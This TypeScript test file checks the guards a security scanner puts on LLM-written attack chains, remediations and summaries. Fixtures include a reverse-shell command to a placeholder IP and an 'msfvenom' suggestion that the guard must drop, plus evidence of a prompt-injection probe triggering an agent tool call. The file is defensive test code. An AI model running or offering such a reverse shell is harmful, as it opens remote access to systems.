import { test } from "node:test";
import assert from "node:assert/strict";
import { chatJson, extractJson, llmConfig, type LlmConfig } from "./llm";
import { buildContext, runAgents } from "./index";
import { guardChains } from "./schemas";
import type { Finding } from "../types";
import type { IngestedFrameworks } from "../frameworks";

const KEY = "nvapi-TEST-SECRET-123";
const cfg: LlmConfig = { provider: "nvidia", apiKey: KEY, model: "test/model", baseUrl: "https://example.invalid/v1", timeoutMs: 1000, maxTokens: 500 };

const fw = {
  versions: {} as IngestedFrameworks["versions"],
  attackTechniqueIds: new Set(["T1078", "T1110"]),
  atlasTechniqueIds: new Set(["AML.T0051"]),
  d3fendIds: new Set(["D3-MFA"]),
  d3fendLabels: { "D3-MFA": "Multi-factor Authentication" },
  owaspAgenticIds: new Set<string>(),
  nistAiRmfIds: new Set<string>(),
  ismIds: new Set<string>(),
  owaspIds: new Set<string>(),
  owaspWebIds: new Set<string>(),
} as IngestedFrameworks;

const finding = (id: string, over: Partial<Finding> = {}): Finding => ({
  id, checkId: "web.headers", assetKind: "surface", assetRef: "https://app.test", title: `t-${id}`,
  description: `desc-${id}`, severity: "high", evidence: ["ev"], mapping: {}, confidence: "high", ...over,
});

const reply = (obj: unknown, status = 200) =>
  new Response(JSON.stringify({ choices: [{ message: { content: "```json\n" + JSON.stringify(obj) + "\n```" } }] }), { status });

test("llmConfig is null without a key and defaults the model", () => {
  assert.equal(llmConfig({}), null);
  assert.equal(llmConfig({ NVIDIA_API_KEY: "k" })?.model, "nvidia/nemotron-3-ultra-550b-a55b");
});

test("extractJson handles fences and prose", () => {
  assert.deepEqual(extractJson('Sure!\n```json\n{"a":1}\n```'), { a: 1 });
  assert.deepEqual(extractJson('here {"b":2} done'), { b: 2 });
  assert.throws(() => extractJson("no json"));
});

test("chatJson retries once on 429 and never leaks the key in errors", async () => {
  let calls = 0;
  const ok = await chatJson([{ role: "user", content: "x" }], cfg, async () => (++calls === 1 ? new Response("", { status: 429 }) : reply({ ok: true })));
  assert.deepEqual(ok, { ok: true });
  assert.equal(calls, 2);

  await assert.rejects(
    chatJson([{ role: "user", content: "x" }], cfg, async () => new Response("", { status: 401 })),
    (e: Error) => !e.message.includes(KEY) && e.message.includes("401"),
  );
});

test("guard drops unknown findings, offensive content and fake technique ids", () => {
  const warnings: string[] = [];
  const chains = guardChains(
    {
      chains: [
        { title: "Account takeover", narrative: "Breached creds plus no MFA.", findingIds: ["f1", "ghost"], attack: ["T1078", "T9999"], atlas: [], severity: "critical" },
        { title: "Shell", narrative: "Use a reverse shell via bash -i >& /dev/tcp/1.2.3.4/4444", findingIds: ["f1"], attack: [], atlas: [], severity: "high" },
        { title: "Only ghosts", narrative: "n/a", findingIds: ["ghost"], attack: [], atlas: [], severity: "low" },
      ],
    },
    [finding("f1", { mapping: { attack: ["T1078"] } })],
    fw,
    warnings,
  );
  assert.equal(chains.length, 1);
  assert.deepEqual(chains[0]!.findingIds, ["f1"]);
  assert.deepEqual(chains[0]!.attack, ["T1078"]);
  assert.ok(warnings.some((w) => w.includes("offensive")));
});

test("personal evidence is reduced to counts before reaching the model", () => {
  const ctx = buildContext([finding("c1", { checkId: "identity.credential_exposure", evidence: ["j***@acme.test — Breach1", "k***@acme.test — Breach2"] })]);
  assert.equal(ctx[0]!.evidence.length, 1);
  assert.ok(!ctx[0]!.evidence[0]!.includes("@"));
});

test("no key → deterministic analysis, no network", async () => {
  const a = await runAgents([finding("f1")], fw, { cfg: null, fetchImpl: async () => { throw new Error("network used"); } });
  assert.equal(a.source, "deterministic");
  assert.equal(a.remediations.length, 1);
});

test("hostile model output is filtered and skipped findings fall back", async () => {
  const fetchImpl = async (_url: string, init: RequestInit) => {
    const body = String(init.body);
    if (body.includes("attack chains")) return reply({ chains: [{ title: "x", narrative: "run msfvenom", findingIds: ["f1"], attack: [], atlas: [], severity: "high" }] });
    if (body.includes("remediation steps")) return reply({ remediations: [{ findingId: "f1", steps: ["Enable HSTS"], d3fend: ["D3-MFA", "D3-FAKE"] }, { findingId: "ghost", steps: ["x"] }] });
    return reply({ headline: "H", executiveSummary: "S", priorities: ["P1"] });
  };
  const a = await runAgents([finding("f1"), finding("f2")], fw, { cfg, fetchImpl });
  assert.equal(a.source, "nvidia:test/model");
  assert.equal(a.chains.length, 0);
  assert.deepEqual(a.remediations.find((r) => r.findingId === "f1")?.d3fend, ["D3-MFA"]);
  assert.equal(a.remediations.find((r) => r.findingId === "f2")?.steps[0], "desc-f2"); // fallback
  assert.equal(a.summary.headline, "H");
});

test("over-long output is trimmed to display caps, not rejected", async () => {
  const { guardSummary } = await import("./schemas");
  const warnings: string[] = [];
  const s = guardSummary({ headline: "H", executiveSummary: "x".repeat(5000), priorities: Array.from({ length: 10 }, (_, i) => `p${i}`) }, warnings);
  assert.ok(s);
  assert.equal(s!.priorities.length, 6);
  assert.ok(s!.executiveSummary.length <= 2000);
  assert.deepEqual(warnings, []);
});

test("blue-team works in small batches; a failed batch only falls back for its own findings", async () => {
  const many = Array.from({ length: 13 }, (_, i) => finding(`f${i}`));
  const blueCalls: string[][] = [];
  const fetchImpl = async (_url: string, init: RequestInit) => {
    const body = String(init.body);
    if (body.includes("attack chains")) return reply({ chains: [] });
    if (body.includes("remediation steps")) {
      const ids = many.map((f) => f.id).filter((id) => body.includes(`\\"id\\":\\"${id}\\"`));
      if (!blueCalls.some((b) => b.join() === ids.join())) blueCalls.push(ids); // a failed call is retried once
      if (ids.includes("f0")) return new Response("", { status: 500 }); // this batch fails
      return reply({ remediations: ids.map((id) => ({ findingId: id, steps: [`fix ${id}`], d3fend: [] })) });
    }
    return reply({ headline: "H", executiveSummary: "S", priorities: ["P1"] });
  };
  const a = await runAgents(many, fw, { cfg, fetchImpl });
  assert.ok(blueCalls.length >= 2, `expected batches, got ${blueCalls.length} call(s)`);
  assert.ok(blueCalls.every((b) => b.length <= 6), "each batch is small");
  assert.deepEqual(blueCalls.flat().sort(), many.map((f) => f.id).sort(), "every finding is in exactly one batch");
  const failedBatch = new Set(blueCalls.find((b) => b.includes("f0")));
  for (const r of a.remediations) {
    assert.equal(r.origin, failedBatch.has(r.findingId) ? "builtin" : "agent", r.findingId);
  }
  assert.equal(a.tailored, many.length - failedBatch.size);
});

test("a remediation step naming a version that is not in the evidence is dropped", async () => {
  const { guardRemediations } = await import("./schemas");
  const warnings: string[] = [];
  const dep = finding("d1", { checkId: "repo.vulnerable_dependency", evidence: ["minimist@1.2.0 — CVE-2021-44906 (prototype pollution) — fixed in 1.2.6"] });
  const out = guardRemediations(
    { remediations: [{ findingId: "d1", steps: ["Upgrade minimist to >=1.2.1", "Upgrade minimist to 1.2.6 or later", "Enable Dependabot alerts"], d3fend: [] }] },
    [dep], fw, warnings,
  );
  assert.deepEqual(out[0]!.steps, ["Upgrade minimist to 1.2.6 or later", "Enable Dependabot alerts"]);
  assert.ok(warnings.some((w) => w.includes("1.2.1")));
});

test("a remediation whose every step names an invented version is dropped entirely", async () => {
  const { guardRemediations } = await import("./schemas");
  const warnings: string[] = [];
  const dep = finding("d1", { evidence: ["minimist@1.2.0 — fixed in 1.2.6"] });
  const out = guardRemediations({ remediations: [{ findingId: "d1", steps: ["Upgrade to 1.2.3"], d3fend: [] }] }, [dep], fw, warnings);
  assert.equal(out.length, 0);
});

test("blue-team never has more than six calls in flight, however many findings there are", async () => {
  const many = Array.from({ length: 40 }, (_, i) => finding(`g${i}`));
  let inFlight = 0, peak = 0;
  const fetchImpl = async (_url: string, init: RequestInit) => {
    const body = String(init.body);
    if (!body.includes("remediation steps")) return reply(body.includes("attack chains") ? { chains: [] } : { headline: "H", executiveSummary: "S", priorities: ["P"] });
    inFlight++; peak = Math.max(peak, inFlight);
    await new Promise((r) => setTimeout(r, 5));
    inFlight--;
    const ids = many.map((f) => f.id).filter((id) => body.includes(`\\"id\\":\\"${id}\\"`));
    return reply({ remediations: ids.map((id) => ({ findingId: id, steps: [`fix ${id}`], d3fend: [] })) });
  };
  const a = await runAgents(many, fw, { cfg, fetchImpl });
  assert.ok(peak <= 6, `peak ${peak}`);
  assert.equal(a.tailored, 40);
});

test("guard drops a chain whose narrative cites a CVE or version that is in no finding", () => {
  const warnings: string[] = [];
  const f = { ...finding("f1"), evidence: ["minimist@1.2.0 — CVE-2021-44906 — fixed in 1.2.6"] };
  const mk = (narrative: string) => ({ title: "Dependency", narrative, findingIds: ["f1"], attack: [], atlas: [], severity: "high" });
  const chains = guardChains(
    { chains: [mk("minimist 1.2.0 (CVE-2021-44906) is fixed in 1.2.6."), mk("This is CVE-2019-99999."), mk("Affects versions before 9.9.9.")] },
    [f], fw, warnings,
  );
  assert.equal(chains.length, 1);
  assert.match(chains[0]!.narrative, /CVE-2021-44906/);
  assert.equal(warnings.filter((w) => /not in the evidence/.test(w)).length, 2);
});

test("guard drops a summary that cites an ungrounded CVE, or states counts that differ from the real ones", async () => {
  const { guardSummary } = await import("./schemas");
  const fs = [{ ...finding("a"), severity: "critical" as const }, { ...finding("b"), severity: "high" as const }, { ...finding("c"), severity: "high" as const }];
  const mk = (executiveSummary: string) => ({ headline: "H", executiveSummary, priorities: ["p"] });
  const ok: string[] = [];
  assert.ok(guardSummary(mk("One critical finding and two high findings across 3 findings. No attack chains were identified."), ok, fs, []));
  assert.deepEqual(ok, []);
  for (const bad of ["Five critical findings need action.", "The run found 40 findings.", "Two attack chains were identified.", "Exploits CVE-2020-0001."]) {
    const w: string[] = [];
    assert.equal(guardSummary(mk(bad), w, fs, []), null, bad);
    assert.equal(w.length, 1, bad);
  }
});

test("a version at the end of a sentence is still checked against the evidence", async () => {
  const { guardRemediations } = await import("./schemas");
  const warnings: string[] = [];
  const out = guardRemediations({ remediations: [{ findingId: "f1", steps: ["Upgrade to 1.2.1.", "Enable dependency alerts."], d3fend: [] }] }, [finding("f1")], fw, warnings);
  assert.deepEqual(out[0]!.steps, ["Enable dependency alerts."]);
});

test("chatJson retries once when the reply has no content", async () => {
  let calls = 0;
  const empty = () => new Response(JSON.stringify({ choices: [{ message: { content: "" } }] }), { status: 200 });
  assert.deepEqual(await chatJson([{ role: "user", content: "x" }], cfg, async () => (++calls === 1 ? empty() : reply({ ok: true }))), { ok: true });
  assert.equal(calls, 2);
  await assert.rejects(chatJson([{ role: "user", content: "x" }], cfg, async () => empty()), /no content/);
});

test("chatJson asks the backup model once when the main model does not answer, and reports it", async () => {
  const models: string[] = [];
  const fetchImpl = async (_u: string, init: RequestInit) => {
    const model = JSON.parse(String(init.body)).model as string;
    models.push(model);
    return model === "test/backup" ? reply({ ok: true }) : new Response("", { status: 503 });
  };
  const used: string[] = [];
  assert.deepEqual(await chatJson([{ role: "user", content: "x" }], { ...cfg, fallbackModel: "test/backup" }, fetchImpl, (m) => used.push(m)), { ok: true });
  assert.deepEqual(models, ["test/model", "test/model", "test/backup"]);
  assert.deepEqual(used, ["test/backup"]);
  await assert.rejects(chatJson([{ role: "user", content: "x" }], cfg, fetchImpl), /HTTP 503/);
});

test("an analysis that used the backup model says so in its source and warnings", async () => {
  const fetchImpl = async (_u: string, init: RequestInit) => {
    const body = JSON.parse(String(init.body)) as { model: string; messages: { content: string }[] };
    const text = body.messages.map((m) => m.content).join(" ");
    if (text.includes("attack chains") && !text.includes("SOC lead") && body.model === "test/model") return new Response("", { status: 503 });
    if (text.includes("remediation steps")) return reply({ remediations: [{ findingId: "f1", steps: ["fix"], d3fend: [] }] });
    if (text.includes("SOC lead")) return reply({ headline: "H", executiveSummary: "S", priorities: ["P"] });
    return reply({ chains: [] });
  };
  const a = await runAgents([finding("f1")], fw, { cfg: { ...cfg, fallbackModel: "test/backup" }, fetchImpl });
  assert.equal(a.source, "nvidia:test/model (+ test/backup)");
  assert.ok(a.warnings.some((w) => /backup model test\/backup/.test(w)));
});

test("prose citing a host, IP address, port or technique id that is in no finding is ungrounded", async () => {
  const { ungrounded } = await import("./schemas");
  const source = "https://app.test listens on 8443; T1078 mapped; 10.1.2.3 seen";
  assert.deepEqual(ungrounded("app.test on port 8443 from 10.1.2.3 (T1078, T1110, D3-MFA). Bind to 127.0.0.1, serve HTTPS on port 443. Uses ASP.NET and package.json.", source, fw), []);
  assert.deepEqual(ungrounded("The admin panel at admin.corp.com (10.9.9.9) on port 2222 allows T1999 and CWE-79.", source, fw).sort(),
    ["10.9.9.9", "CWE-79", "T1999", "admin.corp.com", "port 2222"].sort());
});

test("a remediation step naming a CVE that is not in the finding is dropped", async () => {
  const { guardRemediations } = await import("./schemas");
  const out = guardRemediations({ remediations: [{ findingId: "f1", steps: ["Patch CVE-2020-1234.", "Rotate the key."], d3fend: [] }] }, [finding("f1")], fw, []);
  assert.deepEqual(out[0]!.steps, ["Rotate the key."]);
});

test("a chain keeps only techniques its own findings carry (or their parent), never ones the model adds", () => {
  const warnings: string[] = [];
  const wide = { ...fw, attackTechniqueIds: new Set(["T1078", "T1110", "T1531", "T1552", "T1552.001"]), atlasTechniqueIds: new Set(["AML.T0051", "AML.T0054"]) } as IngestedFrameworks;
  const [c] = guardChains(
    { chains: [{ title: "Secrets to takeover", narrative: "Leaked keys and no MFA.", findingIds: ["f1", "f2"], attack: ["T1078", "T1552", "T1531"], atlas: ["AML.T0051", "AML.T0054"], severity: "high" }] },
    [finding("f1", { mapping: { attack: ["T1552.001"] } }), finding("f2", { mapping: { attack: ["T1078"], atlas: ["AML.T0051"] } })],
    wide, warnings,
  );
  assert.deepEqual(c!.attack, ["T1078", "T1552"]); // T1552 is the parent of T1552.001
  assert.deepEqual(c!.atlas, ["AML.T0051"]);
  assert.ok(warnings.some((w) => w.includes("T1531") && w.includes("AML.T0054")), warnings.join(" | "));
});

test("a chain sentence claiming known CVEs is removed when no linked finding names a CVE", () => {
  const warnings: string[] = [];
  const [c] = guardChains(
    { chains: [{ title: "Old server", narrative: "The server banner reveals Apache 2.4.29. That version allows targeted exploitation of known CVEs. Hide the banner.", findingIds: ["f1"], attack: [], atlas: [], severity: "low" }] },
    [finding("f1", { evidence: ["server: Apache/2.4.29"] })], fw, warnings,
  );
  assert.equal(c!.narrative, "The server banner reveals Apache 2.4.29. Hide the banner.");
  assert.ok(warnings.some((w) => /known CVE/i.test(w)));
});

test("a known-CVE claim must name the CVE or its package, even when another linked finding has a CVE", () => {
  const warnings: string[] = [];
  const [c] = guardChains(
    { chains: [{ title: "Mixed", narrative: "Version disclosure allows targeted exploitation of known vulnerabilities. minimist 1.2.0 has known vulnerabilities (CVE-2021-44906).", findingIds: ["f1", "f2"], attack: [], atlas: [], severity: "high" }] },
    [finding("f1", { evidence: ["server: Apache/2.4.29"] }), finding("f2", { evidence: ["minimist@1.2.0 — CVE-2021-44906 (prototype pollution) — fixed in 1.2.6"] })], fw, warnings,
  );
  assert.equal(c!.narrative, "minimist 1.2.0 has known vulnerabilities (CVE-2021-44906).");
});

test("claims that found credentials are valid are removed: SecRecon never tests credentials", async () => {
  const { guardSummary } = await import("./schemas");
  const warnings: string[] = [];
  const f1 = finding("f1", { evidence: [".env: AWS access key id (AKIA***)"] });
  const [c] = guardChains(
    { chains: [{ title: "Secrets", narrative: "Hardcoded secrets give anyone with repo access valid cloud credentials. Rotate them.", findingIds: ["f1"], attack: [], atlas: [], severity: "high" }] },
    [f1], fw, warnings,
  );
  assert.equal(c!.narrative, "Rotate them.");
  const s = guardSummary({ headline: "H", executiveSummary: "The repo holds hardcoded secrets. These are working credentials an attacker can use today. Rotate them.", priorities: ["Rotate keys"] }, warnings, [f1]);
  assert.equal(s!.executiveSummary, "The repo holds hardcoded secrets. Rotate them.");
  assert.ok(warnings.filter((w) => /never tests whether credentials work/.test(w)).length === 2, warnings.join(" | "));
});

test("claims of credential reuse are removed (SecRecon has no reuse check); a chain titled on one is dropped", async () => {
  const { guardSummary } = await import("./schemas");
  const warnings: string[] = [];
  const f1 = finding("f1", { evidence: [".env: AWS access key id (AKIA***)"] });
  const chains = guardChains(
    { chains: [
      { title: "Secrets", narrative: "The agent leaks keys. These could be the same keys as in the repository. Rotate them.", findingIds: ["f1"], attack: [], atlas: [], severity: "high" },
      { title: "Credential Reuse Across Assets", narrative: "Rotate them.", findingIds: ["f1"], attack: [], atlas: [], severity: "high" },
    ] },
    [f1], fw, warnings,
  );
  assert.equal(chains.length, 1);
  assert.equal(chains[0]!.narrative, "The agent leaks keys. Rotate them.");
  const s = guardSummary({ headline: "H", executiveSummary: "Keys are exposed. Credential reuse is evident across the agent and repo. Rotate them.", priorities: ["p"] }, warnings, [f1]);
  assert.equal(s!.executiveSummary, "Keys are exposed. Rotate them.");
});

test("a sentence saying a tool was triggered must only name tools the probes saw being called", async () => {
  const { guardSummary } = await import("./schemas");
  const warnings: string[] = [];
  const fs = [
    finding("scope", { checkId: "ai.excessive_agency.tool_scope", evidence: ["shell.exec scope=*", "db.query scope=read:all", "http.fetch scope=*"] }),
    finding("abuse", { checkId: "ai.redteam.tool_abuse", evidence: ["tool http.fetch was called with canary ta-1 taken from the document"] }),
  ];
  const s = guardSummary({ headline: "H", executiveSummary: "Injected content triggers tool calls (http.fetch, shell.exec). Injected content triggered http.fetch. Tools are over-scoped (shell.exec, db.query, http.fetch).", priorities: ["p"] }, warnings, fs);
  assert.equal(s!.executiveSummary, "Injected content triggered http.fetch. Tools are over-scoped (shell.exec, db.query, http.fetch).");
  assert.ok(warnings.some((w) => /shell\.exec/.test(w)), warnings.join(" | "));
});
